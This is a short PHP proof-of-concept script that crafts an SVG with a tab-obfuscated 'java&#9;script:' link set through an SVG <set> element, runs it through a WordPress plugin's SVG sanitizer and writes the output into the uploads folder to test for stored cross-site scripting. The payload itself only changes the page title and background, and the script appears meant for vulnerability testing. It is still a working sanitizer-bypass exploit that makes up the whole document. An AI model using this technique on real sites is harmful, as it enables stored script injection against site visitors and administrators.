<?php
$ns='\\blobfolio\\wp\\bm\\svg';
// Observable, non-dialog payload: set document.title and body bg on click.
$raw='<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="300" height="80">'
   .'<a><set attributeName="xlink:href" to="java&#9;script:document.title=%27XSS-FIRED%27;void(document.documentElement.style.background=%27red%27)"/>'
   .'<text x="10" y="45" font-size="20">CLICK ME</text></a></svg>';
$out=call_user_func(array($ns,'sanitize'),$raw,true); // header=true -> exactly as stored
$dir='/var/www/html/wp-content/uploads';
@mkdir($dir,0755,true);
file_put_contents($dir.'/lotf-xss-poc.svg',$out);
echo "WROTE ".strlen($out)." bytes\n---stored svg---\n".$out."\n";
